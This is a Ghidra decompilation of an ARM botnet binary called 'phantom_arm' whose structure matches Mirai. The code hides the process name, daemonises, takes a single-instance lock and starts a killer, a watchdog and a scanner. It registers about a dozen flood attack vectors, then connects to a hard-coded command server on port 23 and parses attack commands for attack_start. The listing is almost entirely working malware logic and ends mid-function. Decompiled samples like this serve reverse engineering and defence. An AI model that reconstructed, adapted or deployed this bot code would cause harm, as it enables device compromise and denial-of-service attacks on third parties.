/*
 * Decompilato con Ghidra 11.4.3
 * Programma: phantom_arm
 * Architettura: ARM:LE:32:v8
 * Filtro funzioni: .*
 */

// ---- _init @ 000100d4 ----

int _init(EVP_PKEY_CTX *ctx)

{
  return (int)ctx;
}

// ---- exit @ 000100e0 ----
void exit(int __status)

{
  uint uVar1;
  uint uVar2;
  uint16_t uVar3;
  int extraout_r0;
  undefined4 uVar4;
  uint32_t uVar5;
  void *__buf;
  __pid_t _Var6;
  undefined4 *extraout_r1;
  int extraout_r1_00;
  int extraout_r1_01;
  undefined4 *puVar7;
  uint uVar8;
  int iVar9;
  undefined4 uVar10;
  int iVar11;
  sockaddr *__addr;
  uint uVar12;
  uint *puVar13;
  byte bStack_609;
  size_t sStack_608;
  uint auStack_604 [5];
  undefined1 auStack_5f0 [32];
  undefined1 auStack_5d0 [32];
  sigset_t sStack_5b0;
  uint auStack_530 [32];
  uint auStack_4b0 [32];
  socklen_t asStack_430 [2];
  undefined4 uStack_428;
  undefined4 uStack_424;
  undefined4 uStack_420;
  undefined4 uStack_41c;
  int iStack_2c;
  
  dummy();
  libc_exit_fini();
  __stdio_exit_needed();
  _Exit(__status);
  sStack_608 = 0;
  iStack_2c = __status;
  sigemptyset(&sStack_5b0);
  sigaddset(&sStack_5b0,2);
  sigprocmask(0,&sStack_5b0,(sigset_t *)0x0);
  signal(0x11,(__sighandler_t)0x1);
  signal(5,(__sighandler_t)(DAT_000107e8 + 0x10164));
  uVar4 = util_local_addr();
  iVar11 = DAT_000107ec + 0x1017c;
  puVar7 = *(undefined4 **)(iVar11 + DAT_000107f0);
  *puVar7 = uVar4;
  uVar5 = DAT_000107f8;
  __addr = *(sockaddr **)(iVar11 + DAT_000107f4);
  __addr->sa_family = 2;
  uVar5 = htonl(uVar5);
  *(uint32_t *)(__addr->sa_data + 2) = uVar5;
  uVar3 = htons(0x17);
  *(uint16_t *)__addr->sa_data = uVar3;
  table_init();
  *(int *)(DAT_000107fc + 0x101c0) = DAT_00010800 + 0x101c4;
  rand_init();
  util_zero(auStack_5d0,0x20);
  if ((extraout_r0 == 2) && (iVar11 = util_strlen(extraout_r1[1]), iVar11 < 0x20)) {
    util_strcpy(auStack_5d0,extraout_r1[1]);
    uVar10 = extraout_r1[1];
    uVar4 = util_strlen(uVar10);
    util_zero(uVar10,uVar4);
  }
  else {
    iVar9 = DAT_00010804 + 0x101e8;
    iVar11 = util_strlen(iVar9);
    if (iVar11 < 0x20) {
      util_strcpy(auStack_5d0,iVar9);
    }
  }
  uVar4 = rand_next();
  iVar11 = util_strlen(*extraout_r1);
  __aeabi_uidivmod(uVar4,0x14 - iVar11);
  iVar11 = util_strlen(*extraout_r1);
  rand_alpha_str(auStack_5f0,iVar11 + extraout_r1_00);
  auStack_5f0[iVar11 + extraout_r1_00] = 0;
  util_strcpy(*extraout_r1,auStack_5f0);
  util_zero(auStack_5f0,0x20);
  uVar4 = rand_next();
  iVar11 = util_strlen(*extraout_r1);
  __aeabi_uidivmod(uVar4,0x14 - iVar11);
  iVar11 = util_strlen(*extraout_r1);
  rand_alpha_str(auStack_5f0,iVar11 + extraout_r1_01);
  auStack_5f0[iVar11 + extraout_r1_01] = 0;
  prctl(0xf,auStack_5f0);
  table_unlock_val(3);
  __buf = (void *)table_retrieve_val(3,&sStack_608);
  write(1,__buf,sStack_608);
  write(1,(void *)(DAT_00010808 + 0x102ec),1);
  table_lock_val(3);
  _Var6 = fork();
  if (0 < _Var6) {
    return;
  }
  setsid();
  iVar11 = 0;
  close(0);
  close(1);
  close(2);
  uVar4 = DAT_00010810;
  auStack_4b0[0] = *(uint *)(DAT_0001080c + 0x10390);
  auStack_4b0[1] = *(undefined4 *)(DAT_0001080c + 0x10394);
  auStack_4b0[2] = *(undefined4 *)(DAT_0001080c + 0x10398);
  puVar13 = auStack_4b0;
  do {
    iVar9 = open((char *)*puVar13,0x42,uVar4);
    if (iVar9 != -1) {
      uStack_428 = 0;
      uStack_424 = 0;
      uStack_420 = 0;
      uStack_41c = 0;
      asStack_430[0] = 1;
      iVar11 = fcntl(iVar9,0xd,asStack_430);
      if (iVar11 == -1) {
        close(iVar9);
        _exit(0);
      }
      break;
    }
    iVar11 = iVar11 + 1;
    puVar13 = puVar13 + 1;
  } while (iVar11 != 3);
  iVar11 = 0;
  attack_init();
  killer_init();
  watchdog_maintain();
  start_scanner();
LAB_000103f0:
  do {
    while( true ) {
      do {
        memset(auStack_530,0,0x80);
        memset(auStack_4b0,0,0x80);
        uVar8 = *(uint *)(DAT_00010814 + 0x1041c);
        if (uVar8 != 0xffffffff) {
          auStack_4b0[(uVar8 >> 5) - 0x20] = 1 << (uVar8 & 0x1f);
        }
        puVar13 = (uint *)(DAT_00010818 + 0x1044c);
        uVar12 = *puVar13;
        if (uVar12 == 0xffffffff) {
          uVar8 = socket(2,1,0);
          *puVar13 = uVar8;
          if (uVar8 == 0xffffffff) {
            uVar8 = *(uint *)(DAT_0001084c + 0x10740);
            uVar12 = 0xffffffff;
          }
          else {
            uVar12 = fcntl(uVar8,3,0);
            fcntl(uVar8,4,uVar12 | 0x800);
            if (*(code **)(DAT_00010834 + 0x10614) != (code *)0x0) {
              (**(code **)(DAT_00010834 + 0x10614))();
            }
            puVar13 = (uint *)(DAT_00010838 + 0x10634);
            *(undefined1 *)(DAT_0001083c + 0x10638) = 1;
            connect(*puVar13,__addr,0x10);
            uVar12 = *puVar13;
            uVar8 = *(uint *)(DAT_00010840 + 0x10654);
          }
        }
        uVar2 = 1 << (uVar12 & 0x1f);
        uVar1 = uVar12 >> 5;
        if (*(char *)(DAT_0001081c + 0x10464) == '\0') {
          auStack_4b0[uVar1 - 0x20] = auStack_4b0[uVar1 - 0x20] | uVar2;
        }
        else {
          auStack_4b0[uVar1] = auStack_4b0[uVar1] | uVar2;
        }
        if ((int)uVar12 < (int)uVar8) {
          uVar12 = uVar8;
        }
        auStack_604[3] = 0;
        auStack_604[4] = 0;
        auStack_604[1] = 10;
        auStack_604[2] = 0;
        iVar9 = __select_time64(uVar12 + 1,auStack_530,auStack_4b0,0,auStack_604 + 1);
      } while (iVar9 == -1);
      if (iVar9 == 0) {
        uVar12 = iVar11 * -0x55555555;
        asStack_430[0] = asStack_430[0] & 0xffff0000;
        uVar8 = iVar11 * -0x80000000;
        iVar11 = iVar11 + 1;
        if ((uVar12 >> 1 | uVar8) <= DAT_00010820) {
          send(*(int *)(DAT_00010824 + 0x10518),asStack_430,2,0x4000);
        }
      }
      puVar13 = (uint *)(DAT_0001082c + 0x10530);
      uVar8 = *puVar13;
      if (*(char *)(DAT_00010828 + 0x10524) == '\0') break;
      *(char *)(DAT_00010828 + 0x10524) = '\0';
      if ((auStack_4b0[uVar8 >> 5] >> (uVar8 & 0x1f) & 1) == 0) {
        if (uVar8 != 0xffffffff) {
          close(uVar8);
        }
        *(undefined4 *)(DAT_00010830 + 0x10578) = 0xffffffff;
        sleep(1);
      }
      else {
        auStack_604[0] = 0;
        asStack_430[0] = 4;
        getsockopt(uVar8,1,4,auStack_604,asStack_430);
        if (auStack_604[0] == 0) {
          bStack_609 = util_strlen(auStack_5d0);
          uVar4 = util_local_addr();
          iVar9 = DAT_00010848;
          *puVar7 = uVar4;
          send(*puVar13,(void *)(iVar9 + 0x106fc),4,0x4000);
          send(*puVar13,&bStack_609,1,0x4000);
          if (bStack_609 != 0) {
            send(*puVar13,auStack_5d0,(uint)bStack_609,0x4000);
          }
        }
        else {
          close(*puVar13);
          *puVar13 = 0xffffffff;
          uVar8 = rand_next();
          sleep(uVar8 + (uint)((ulonglong)DAT_00010844 * (ulonglong)uVar8 >> 0x23) * -10 + 1);
        }
      }
    }
  } while ((uVar8 == 0xffffffff) || ((auStack_4b0[(uVar8 >> 5) - 0x20] >> (uVar8 & 0x1f) & 1) == 0))
  ;
  auStack_604[0] = auStack_604[0] & 0xffff0000;
  iVar9 = recv_full(uVar8,auStack_604,2);
  if (iVar9 == 2) goto LAB_00010744;
  goto LAB_000105c0;
LAB_00010744:
  uVar3 = ntohs((uint16_t)auStack_604[0]);
  auStack_604[0] = CONCAT22(auStack_604[0]._2_2_,uVar3);
  if (uVar3 != 0) {
    if (uVar3 < 0x401) {
      uVar8 = recv_full(*puVar13,asStack_430,uVar3);
      if ((auStack_604[0] & 0xffff) == uVar8) {
        if ((auStack_604[0] & 0xffff) != 0) {
          attack_parse(asStack_430);
        }
      }
      else {
LAB_000105c0:
        teardown_connection();
      }
    }
    else {
      close(*puVar13);
      *puVar13 = 0xffffffff;
    }
  }
  goto LAB_000103f0;
}

// ---- main @ 000100fc ----
undefined4 main(int param_1,undefined4 *param_2)

{
  uint uVar1;
  uint uVar2;
  uint16_t uVar3;
  undefined4 uVar4;
  uint32_t uVar5;
  void *__buf;
  __pid_t _Var6;
  int extraout_r1;
  int extraout_r1_00;
  undefined4 *puVar7;
  uint uVar8;
  int iVar9;
  undefined4 uVar10;
  int iVar11;
  sockaddr *__addr;
  uint uVar12;
  uint *puVar13;
  byte local_601;
  size_t local_600;
  uint local_5fc [5];
  undefined1 auStack_5e8 [32];
  undefined1 auStack_5c8 [32];
  sigset_t sStack_5a8;
  uint auStack_528 [32];
  uint auStack_4a8 [32];
  socklen_t local_428 [2];
  undefined4 local_420;
  undefined4 local_41c;
  undefined4 local_418;
  undefined4 local_414;
  
  local_600 = 0;
  sigemptyset(&sStack_5a8);
  sigaddset(&sStack_5a8,2);
  sigprocmask(0,&sStack_5a8,(sigset_t *)0x0);
  signal(0x11,(__sighandler_t)0x1);
  signal(5,(__sighandler_t)(DAT_000107e8 + 0x10164));
  uVar4 = util_local_addr();
  iVar11 = DAT_000107ec + 0x1017c;
  puVar7 = *(undefined4 **)(iVar11 + DAT_000107f0);
  *puVar7 = uVar4;
  uVar5 = DAT_000107f8;
  __addr = *(sockaddr **)(iVar11 + DAT_000107f4);
  __addr->sa_family = 2;
  uVar5 = htonl(uVar5);
  *(uint32_t *)(__addr->sa_data + 2) = uVar5;
  uVar3 = htons(0x17);
  *(uint16_t *)__addr->sa_data = uVar3;
  table_init();
  *(int *)(DAT_000107fc + 0x101c0) = DAT_00010800 + 0x101c4;
  rand_init();
  util_zero(auStack_5c8,0x20);
  if ((param_1 == 2) && (iVar11 = util_strlen(param_2[1]), iVar11 < 0x20)) {
    util_strcpy(auStack_5c8,param_2[1]);
    uVar10 = param_2[1];
    uVar4 = util_strlen(uVar10);
    util_zero(uVar10,uVar4);
  }
  else {
    iVar9 = DAT_00010804 + 0x101e8;
    iVar11 = util_strlen(iVar9);
    if (iVar11 < 0x20) {
      util_strcpy(auStack_5c8,iVar9);
    }
  }
  uVar4 = rand_next();
  iVar11 = util_strlen(*param_2);
  __aeabi_uidivmod(uVar4,0x14 - iVar11);
  iVar11 = util_strlen(*param_2);
  rand_alpha_str(auStack_5e8,iVar11 + extraout_r1);
  auStack_5e8[iVar11 + extraout_r1] = 0;
  util_strcpy(*param_2,auStack_5e8);
  util_zero(auStack_5e8,0x20);
  uVar4 = rand_next();
  iVar11 = util_strlen(*param_2);
  __aeabi_uidivmod(uVar4,0x14 - iVar11);
  iVar11 = util_strlen(*param_2);
  rand_alpha_str(auStack_5e8,iVar11 + extraout_r1_00);
  auStack_5e8[iVar11 + extraout_r1_00] = 0;
  prctl(0xf,auStack_5e8);
  table_unlock_val(3);
  __buf = (void *)table_retrieve_val(3,&local_600);
  write(1,__buf,local_600);
  write(1,(void *)(DAT_00010808 + 0x102ec),1);
  table_lock_val(3);
  _Var6 = fork();
  if (0 < _Var6) {
    return 0;
  }
  setsid();
  iVar11 = 0;
  close(0);
  close(1);
  close(2);
  uVar4 = DAT_00010810;
  auStack_4a8[0] = *(uint *)(DAT_0001080c + 0x10390);
  auStack_4a8[1] = *(undefined4 *)(DAT_0001080c + 0x10394);
  auStack_4a8[2] = *(undefined4 *)(DAT_0001080c + 0x10398);
  puVar13 = auStack_4a8;
  do {
    iVar9 = open((char *)*puVar13,0x42,uVar4);
    if (iVar9 != -1) {
      local_420 = 0;
      local_41c = 0;
      local_418 = 0;
      local_414 = 0;
      local_428[0] = 1;
      iVar11 = fcntl(iVar9,0xd,local_428);
      if (iVar11 == -1) {
        close(iVar9);
        _exit(0);
      }
      break;
    }
    iVar11 = iVar11 + 1;
    puVar13 = puVar13 + 1;
  } while (iVar11 != 3);
  iVar11 = 0;
  attack_init();
  killer_init();
  watchdog_maintain();
  start_scanner();
LAB_000103f0:
  do {
    while( true ) {
      do {
        memset(auStack_528,0,0x80);
        memset(auStack_4a8,0,0x80);
        uVar8 = *(uint *)(DAT_00010814 + 0x1041c);
        if (uVar8 != 0xffffffff) {
          auStack_4a8[(uVar8 >> 5) - 0x20] = 1 << (uVar8 & 0x1f);
        }
        puVar13 = (uint *)(DAT_00010818 + 0x1044c);
        uVar12 = *puVar13;
        if (uVar12 == 0xffffffff) {
          uVar8 = socket(2,1,0);
          *puVar13 = uVar8;
          if (uVar8 == 0xffffffff) {
            uVar8 = *(uint *)(DAT_0001084c + 0x10740);
            uVar12 = 0xffffffff;
          }
          else {
            uVar12 = fcntl(uVar8,3,0);
            fcntl(uVar8,4,uVar12 | 0x800);
            if (*(code **)(DAT_00010834 + 0x10614) != (code *)0x0) {
              (**(code **)(DAT_00010834 + 0x10614))();
            }
            puVar13 = (uint *)(DAT_00010838 + 0x10634);
            *(undefined1 *)(DAT_0001083c + 0x10638) = 1;
            connect(*puVar13,__addr,0x10);
            uVar12 = *puVar13;
            uVar8 = *(uint *)(DAT_00010840 + 0x10654);
          }
        }
        uVar2 = 1 << (uVar12 & 0x1f);
        uVar1 = uVar12 >> 5;
        if (*(char *)(DAT_0001081c + 0x10464) == '\0') {
          auStack_4a8[uVar1 - 0x20] = auStack_4a8[uVar1 - 0x20] | uVar2;
        }
        else {
          auStack_4a8[uVar1] = auStack_4a8[uVar1] | uVar2;
        }
        if ((int)uVar12 < (int)uVar8) {
          uVar12 = uVar8;
        }
        local_5fc[3] = 0;
        local_5fc[4] = 0;
        local_5fc[1] = 10;
        local_5fc[2] = 0;
        iVar9 = __select_time64(uVar12 + 1,auStack_528,auStack_4a8,0,local_5fc + 1);
      } while (iVar9 == -1);
      if (iVar9 == 0) {
        uVar12 = iVar11 * -0x55555555;
        local_428[0] = local_428[0] & 0xffff0000;
        uVar8 = iVar11 * -0x80000000;
        iVar11 = iVar11 + 1;
        if ((uVar12 >> 1 | uVar8) <= DAT_00010820) {
          send(*(int *)(DAT_00010824 + 0x10518),local_428,2,0x4000);
        }
      }
      puVar13 = (uint *)(DAT_0001082c + 0x10530);
      uVar8 = *puVar13;
      if (*(char *)(DAT_00010828 + 0x10524) == '\0') break;
      *(char *)(DAT_00010828 + 0x10524) = '\0';
      if ((auStack_4a8[uVar8 >> 5] >> (uVar8 & 0x1f) & 1) == 0) {
        if (uVar8 != 0xffffffff) {
          close(uVar8);
        }
        *(undefined4 *)(DAT_00010830 + 0x10578) = 0xffffffff;
        sleep(1);
      }
      else {
        local_5fc[0] = 0;
        local_428[0] = 4;
        getsockopt(uVar8,1,4,local_5fc,local_428);
        if (local_5fc[0] == 0) {
          local_601 = util_strlen(auStack_5c8);
          uVar4 = util_local_addr();
          iVar9 = DAT_00010848;
          *puVar7 = uVar4;
          send(*puVar13,(void *)(iVar9 + 0x106fc),4,0x4000);
          send(*puVar13,&local_601,1,0x4000);
          if (local_601 != 0) {
            send(*puVar13,auStack_5c8,(uint)local_601,0x4000);
          }
        }
        else {
          close(*puVar13);
          *puVar13 = 0xffffffff;
          uVar8 = rand_next();
          sleep(uVar8 + (uint)((ulonglong)DAT_00010844 * (ulonglong)uVar8 >> 0x23) * -10 + 1);
        }
      }
    }
  } while ((uVar8 == 0xffffffff) || ((auStack_4a8[(uVar8 >> 5) - 0x20] >> (uVar8 & 0x1f) & 1) == 0))
  ;
  local_5fc[0] = local_5fc[0] & 0xffff0000;
  iVar9 = recv_full(uVar8,local_5fc,2);
  if (iVar9 == 2) goto LAB_00010744;
  goto LAB_000105c0;
LAB_00010744:
  uVar3 = ntohs((uint16_t)local_5fc[0]);
  local_5fc[0] = CONCAT22(local_5fc[0]._2_2_,uVar3);
  if (uVar3 != 0) {
    if (uVar3 < 0x401) {
      uVar8 = recv_full(*puVar13,local_428,uVar3);
      if ((local_5fc[0] & 0xffff) == uVar8) {
        if ((local_5fc[0] & 0xffff) != 0) {
          attack_parse(local_428);
        }
      }
      else {
LAB_000105c0:
        teardown_connection();
      }
    }
    else {
      close(*puVar13);
      *puVar13 = 0xffffffff;
    }
  }
  goto LAB_000103f0;
}

// ---- _start @ 00010850 ----
void processEntry _start(void)

{
  _start_c();
  halt_baddata();
}

// ---- _start_c @ 00010874 ----

void _start_c(undefined4 *param_1,undefined4 param_2,undefined4 param_3)

{
  int iVar1;
  
  iVar1 = DAT_000108bc + 0x10894;
  __libc_start_main(*(undefined4 *)(iVar1 + DAT_000108c4),*param_1,param_1 + 1,
                    *(undefined4 *)(iVar1 + DAT_000108c0),*(undefined4 *)(iVar1 + DAT_000108c8),0,
                    param_3);
  return;
}

// ---- deregister_tm_clones @ 000108cc ----

void deregister_tm_clones(void)

{
  if (DAT_000108f0 == DAT_000108ec) {
    return;
  }
  if (DAT_000108f4 == (code *)0x0) {
    return;
  }
  (*DAT_000108f4)();
  return;
}

// ---- register_tm_clones @ 000108f8 ----

void register_tm_clones(void)

{
  if ((DAT_00010928 - DAT_00010924 >> 2) - (DAT_00010928 - DAT_00010924 >> 0x1f) >> 1 == 0) {
    return;
  }
  if (DAT_0001092c == (code *)0x0) {
    return;
  }
  (*DAT_0001092c)();
  return;
}

// ---- __do_global_dtors_aux @ 00010930 ----

undefined4 __do_global_dtors_aux(undefined4 param_1)

{
  char *pcVar1;
  undefined4 uVar2;
  
  pcVar1 = DAT_00010968;
  if (*DAT_00010968 != '\0') {
    return param_1;
  }
  uVar2 = deregister_tm_clones();
  if (DAT_0001096c != 0) {
    uVar2 = DAT_00010970;
  }
  *pcVar1 = '\x01';
  return uVar2;
}

// ---- frame_dummy @ 00010974 ----

void frame_dummy(void)

{
  if (DAT_0001099c != 0) {
    register_tm_clones(DAT_000109a4,DAT_000109a0);
    return;
  }
  register_tm_clones();
  return;
}

// ---- attack_init @ 000109a8 ----

undefined4 attack_init(void)

{
  byte bVar1;
  undefined4 *puVar2;
  int iVar3;
  int iVar4;
  byte *pbVar5;
  int *piVar6;
  int iVar7;
  
  puVar2 = (undefined4 *)calloc(1,8);
  pbVar5 = (byte *)(DAT_00010d88 + 0x109cc);
  iVar7 = DAT_00010d8c + 0x109d4;
  bVar1 = *pbVar5;
  piVar6 = (int *)(DAT_00010d94 + 0x109e4);
  *puVar2 = *(undefined4 *)(iVar7 + DAT_00010d90);
  iVar3 = realloc(*piVar6,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *pbVar5 = bVar1 + 1;
  *piVar6 = iVar3;
  *(undefined4 **)(iVar3 + (uint)bVar1 * 4) = puVar2;
  puVar2 = (undefined4 *)calloc(1,8);
  iVar4 = DAT_00010d98;
  *(undefined1 *)(puVar2 + 1) = 1;
  bVar1 = *pbVar5;
  *puVar2 = *(undefined4 *)(iVar7 + iVar4);
  iVar3 = realloc(iVar3,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *pbVar5 = bVar1 + 1;
  *piVar6 = iVar3;
  *(undefined4 **)(iVar3 + (uint)bVar1 * 4) = puVar2;
  puVar2 = (undefined4 *)calloc(1,8);
  iVar4 = DAT_00010d9c;
  *(undefined1 *)(puVar2 + 1) = 2;
  bVar1 = *pbVar5;
  *puVar2 = *(undefined4 *)(iVar7 + iVar4);
  iVar3 = realloc(iVar3,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *pbVar5 = bVar1 + 1;
  *piVar6 = iVar3;
  *(undefined4 **)(iVar3 + (uint)bVar1 * 4) = puVar2;
  puVar2 = (undefined4 *)calloc(1,8);
  iVar4 = DAT_00010da0;
  *(undefined1 *)(puVar2 + 1) = 3;
  bVar1 = *pbVar5;
  *puVar2 = *(undefined4 *)(iVar7 + iVar4);
  iVar3 = realloc(iVar3,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *pbVar5 = bVar1 + 1;
  *piVar6 = iVar3;
  *(undefined4 **)(iVar3 + (uint)bVar1 * 4) = puVar2;
  puVar2 = (undefined4 *)calloc(1,8);
  iVar4 = DAT_00010da4;
  *(undefined1 *)(puVar2 + 1) = 9;
  bVar1 = *pbVar5;
  *puVar2 = *(undefined4 *)(iVar7 + iVar4);
  iVar3 = realloc(iVar3,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *pbVar5 = bVar1 + 1;
  *piVar6 = iVar3;
  *(undefined4 **)(iVar3 + (uint)bVar1 * 4) = puVar2;
  puVar2 = (undefined4 *)calloc(1,8);
  iVar4 = DAT_00010da8;
  *(undefined1 *)(puVar2 + 1) = 4;
  bVar1 = *pbVar5;
  *puVar2 = *(undefined4 *)(iVar7 + iVar4);
  iVar3 = realloc(iVar3,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *pbVar5 = bVar1 + 1;
  *piVar6 = iVar3;
  *(undefined4 **)(iVar3 + (uint)bVar1 * 4) = puVar2;
  puVar2 = (undefined4 *)calloc(1,8);
  iVar4 = DAT_00010dac;
  *(undefined1 *)(puVar2 + 1) = 5;
  bVar1 = *pbVar5;
  *puVar2 = *(undefined4 *)(iVar7 + iVar4);
  iVar3 = realloc(iVar3,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *pbVar5 = bVar1 + 1;
  *piVar6 = iVar3;
  *(undefined4 **)(iVar3 + (uint)bVar1 * 4) = puVar2;
  puVar2 = (undefined4 *)calloc(1,8);
  iVar4 = DAT_00010db0;
  *(undefined1 *)(puVar2 + 1) = 6;
  bVar1 = *pbVar5;
  *puVar2 = *(undefined4 *)(iVar7 + iVar4);
  iVar3 = realloc(iVar3,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *pbVar5 = bVar1 + 1;
  *piVar6 = iVar3;
  *(undefined4 **)(iVar3 + (uint)bVar1 * 4) = puVar2;
  puVar2 = (undefined4 *)calloc(1,8);
  iVar4 = DAT_00010db4;
  *(undefined1 *)(puVar2 + 1) = 0xb;
  bVar1 = *pbVar5;
  *puVar2 = *(undefined4 *)(iVar7 + iVar4);
  iVar3 = realloc(iVar3,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *pbVar5 = bVar1 + 1;
  *piVar6 = iVar3;
  *(undefined4 **)(iVar3 + (uint)bVar1 * 4) = puVar2;
  puVar2 = (undefined4 *)calloc(1,8);
  iVar4 = DAT_00010db8;
  *(undefined1 *)(puVar2 + 1) = 7;
  bVar1 = *pbVar5;
  *puVar2 = *(undefined4 *)(iVar7 + iVar4);
  iVar3 = realloc(iVar3,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *pbVar5 = bVar1 + 1;
  *piVar6 = iVar3;
  *(undefined4 **)(iVar3 + (uint)bVar1 * 4) = puVar2;
  puVar2 = (undefined4 *)calloc(1,8);
  iVar4 = DAT_00010dbc;
  *(undefined1 *)(puVar2 + 1) = 8;
  bVar1 = *pbVar5;
  *puVar2 = *(undefined4 *)(iVar7 + iVar4);
  iVar3 = realloc(iVar3,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *pbVar5 = bVar1 + 1;
  *piVar6 = iVar3;
  *(undefined4 **)(iVar3 + (uint)bVar1 * 4) = puVar2;
  puVar2 = (undefined4 *)calloc(1,8);
  iVar4 = DAT_00010dc0;
  *(undefined1 *)(puVar2 + 1) = 10;
  bVar1 = *pbVar5;
  *puVar2 = *(undefined4 *)(iVar7 + iVar4);
  iVar4 = realloc(iVar3,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *pbVar5 = bVar1 + 1;
  *piVar6 = iVar4;
  *(undefined4 **)(iVar4 + (uint)bVar1 * 4) = puVar2;
  return 1;
}

// ---- attack_start @ 00010dc4 ----

void attack_start(uint param_1,uint param_2,undefined4 param_3,undefined4 param_4,undefined1 param_5
                 ,undefined4 param_6)

{
  __pid_t _Var1;
  uint uVar2;
  int *piVar3;
  
  _Var1 = fork();
  if (0 < _Var1 || _Var1 == -1) {
    return;
  }
  _Var1 = fork();
  if (_Var1 != -1) {
    if (_Var1 == 0) {
      sleep(param_1);
      _Var1 = getppid();
      kill(_Var1,9);
      exit(0);
    }
    if (*(byte *)(DAT_00010ea4 + 0x10e2c) != 0) {
      piVar3 = (int *)(*(int *)(DAT_00010ea8 + 0x10e40) + -4);
      uVar2 = 0;
      do {
        piVar3 = piVar3 + 1;
        if (*(byte *)((undefined4 *)*piVar3 + 1) == param_2) {
          (**(code **)*piVar3)(param_3,param_4,param_5,param_6);
          break;
        }
        uVar2 = uVar2 + 1;
      } while (*(byte *)(DAT_00010ea4 + 0x10e2c) != uVar2);
    }
  }
  exit(0);
}

// ---- attack_parse @ 00010eac ----

void attack_parse(uint32_t *param_1,uint param_2)

{
  undefined1 uVar1;
  uint32_t uVar2;
  uint32_t uVar3;
  undefined2 *puVar4;
  void *pvVar5;
  void *pvVar6;
  int *piVar7;
  undefined4 uVar8;
  int iVar9;
  undefined4 *puVar10;
  undefined2 *puVar12;
  int iVar13;
  uint __nmemb;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  int iVar17;
  undefined4 *puVar18;
  undefined4 *puVar11;
  
  if (param_2 < 4) {
    return;
  }
  uVar3 = ntohl(*param_1);
  if (param_2 == 4) {
    return;
  }
  uVar2 = param_1[1];
  if (param_2 == 5) {
    return;
  }
  uVar16 = (uint)*(byte *)((int)param_1 + 5);
  if (uVar16 == 0) {
    return;
  }
  uVar15 = uVar16 * 5;
  if (param_2 - 6 < uVar15) {
    return;
  }
  puVar4 = (undefined2 *)calloc(uVar16,0x18);
  puVar18 = (undefined4 *)((int)param_1 + 6);
  puVar11 = puVar18;
  puVar12 = puVar4;
  do {
    puVar10 = (undefined4 *)((int)puVar11 + 5);
    uVar8 = *puVar11;
    *(undefined4 *)(puVar12 + 8) = uVar8;
    *(undefined4 *)(puVar12 + 2) = uVar8;
    uVar1 = *(undefined1 *)(puVar11 + 1);
    *puVar12 = 2;
    *(undefined1 *)(puVar12 + 10) = uVar1;
    puVar12 = puVar12 + 0xc;
    puVar11 = puVar10;
  } while ((undefined4 *)((int)param_1 + uVar15 + 6) != puVar10);
  iVar13 = (param_2 - 6) + uVar16 * -5;
  if (iVar13 == 0) {
    if (puVar4 == (undefined2 *)0x0) {
      return;
    }
    free(puVar4);
    return;
  }
  __nmemb = (uint)*(byte *)((int)puVar18 + uVar15);
  if (__nmemb == 0) {
    pvVar5 = (void *)0x0;
LAB_00011070:
    piVar7 = __errno_location();
    *piVar7 = 0;
    attack_start(uVar3,(char)uVar2,uVar16,puVar4,__nmemb,pvVar5);
LAB_0001109c:
    if (puVar4 != (undefined2 *)0x0) goto LAB_00011010;
  }
  else {
    pvVar5 = calloc(__nmemb,8);
    iVar13 = iVar13 + -1;
    if (iVar13 == 0) goto LAB_0001109c;
    *(undefined1 *)((int)pvVar5 + 4) = *(undefined1 *)((int)puVar18 + uVar15 + 1);
    if (iVar13 != 1) {
      iVar9 = (int)puVar18 + uVar15 + 1;
      uVar15 = 0;
      while( true ) {
        uVar14 = (uint)*(byte *)(iVar9 + 1);
        iVar17 = iVar9 + 2;
        if (iVar13 + -2 < (int)uVar14) break;
        pvVar6 = calloc(uVar14 + 1,1);
        *(void **)((int)pvVar5 + uVar15 * 8) = pvVar6;
        uVar15 = uVar15 + 1;
        util_memcpy(pvVar6,iVar17,uVar14);
        iVar13 = (iVar13 + -2) - uVar14;
        iVar9 = iVar17 + uVar14;
        if (uVar15 == __nmemb) goto LAB_00011070;
        if ((iVar13 == 0) ||
           (*(undefined1 *)((int)pvVar5 + uVar15 * 8 + 4) = *(undefined1 *)(iVar17 + uVar14),
           iVar13 == 1)) break;
      }
    }
    if (puVar4 == (undefined2 *)0x0) goto LAB_00011020;
LAB_00011010:
    free(puVar4);
  }
  if (pvVar5 == (void *)0x0) {
    return;
  }
LAB_00011020:
  if (__nmemb != 0) {
    uVar16 = 0;
    do {
      iVar13 = uVar16 * 8;
      uVar16 = uVar16 + 1;
      if (*(int *)((int)pvVar5 + iVar13) != 0) {
        free();
      }
    } while (__nmemb != uVar16);
  }
  free(pvVar5);
  return;
}

// ---- attack_get_opt_str @ 000110b0 ----

undefined4 attack_get_opt_str(int param_1,undefined4 *param_2,uint param_3,undefined4 param_4)

{
  int iVar1;
  
  if (param_1 != 0) {
    iVar1 = 0;
    do {
      iVar1 = iVar1 + 1;
      if (*(byte *)(param_2 + 1) == param_3) {
        return *param_2;
      }
      param_2 = param_2 + 2;
    } while (iVar1 != param_1);
  }
  return param_4;
}

// ---- attack_get_opt_int @ 000110f0 ----

void attack_get_opt_int(int param_1,int *param_2,uint param_3)

{
  int iVar1;
  
  if (param_1 != 0) {
    iVar1 = 0;
    do {
      iVar1 = iVar1 + 1;
      if (*(byte *)(param_2 + 1) == param_3) {
        if (*param_2 == 0) {
          return;
        }
        util_atoi(*param_2,10);
        return;
      }
      param_2 = param_2 + 2;
    } while (iVar1 != param_1);
  }
  return;
}

// ---- attack_get_opt_ip @ 00011140 ----

void attack_get_opt_ip(int param_1,undefined4 *param_2,uint param_3)

{
  int iVar1;
  
  if (param_1 != 0) {
    iVar1 = 0;
    do {
      iVar1 = iVar1 + 1;
      if (*(byte *)(param_2 + 1) == param_3) {
        if ((char *)*param_2 == (char *)0x0) {
          return;
        }
        inet_addr((char *)*param_2);
        return;
      }
      param_2 = param_2 + 2;
    } while (iVar1 != param_1);
  }
  return;
}

// ---- get_dns_resolver @ 0001118c ----

